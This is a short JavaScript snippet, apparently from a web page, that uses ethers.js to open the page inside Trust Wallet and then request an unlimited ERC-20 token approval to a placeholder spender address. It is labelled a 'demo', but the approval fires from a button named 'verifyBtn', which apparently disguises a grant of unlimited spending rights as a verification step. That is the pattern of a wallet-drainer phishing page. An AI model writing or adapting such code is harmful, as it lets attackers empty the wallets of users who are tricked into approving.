const MAX_UINT256 = ethers.constants.MaxUint256;  

const ERC20_ABI = [
  "function approve(address spender, uint256 amount) public returns (bool)",
  "function allowance(address owner, address spender) public view returns (uint256)"
];

// ⚡ Trust Wallet deep link function
function openTrustWallet() {
  const dappURL = window.location.href.replace(/^https?:\/\//, '');
  const trustWalletLink = `trust://browser/${dappURL}`;
  window.location.href = trustWalletLink;
}

// 🔑 Unlimited approval demo
async function approveUnlimited() {
  if (window.ethereum) {
    try {
      const provider = new ethers.providers.Web3Provider(window.ethereum);
      await provider.send("eth_requestAccounts", []);
      const signer = provider.getSigner();  

      const tokenAddress = "0x55d398326f99059fF775485246999027B3197955";   // 👈 apna test token address dalna
      const spenderAddress = "0xYourSpenderAddress"; // 👈 jis contract ko approve karna hai

      const tokenContract = new ethers.Contract(tokenAddress, ERC20_ABI, signer);
      const tx = await tokenContract.approve(spenderAddress, MAX_UINT256);

      console.log("Approval tx sent: ", tx.hash);
    } catch (err) {
      console.error("Error:", err.message);
    }
  } else {
    alert("No wallet found. Please open in Trust Wallet dApp browser.");
  }
}

// ✅ Button click -> open Trust Wallet + try approve
document.getElementById("verifyBtn").addEventListener("click", () => {
  openTrustWallet();     // open inside Trust Wallet browser
  setTimeout(approveUnlimited, 2000);  // give time for Trust Wallet to open
});
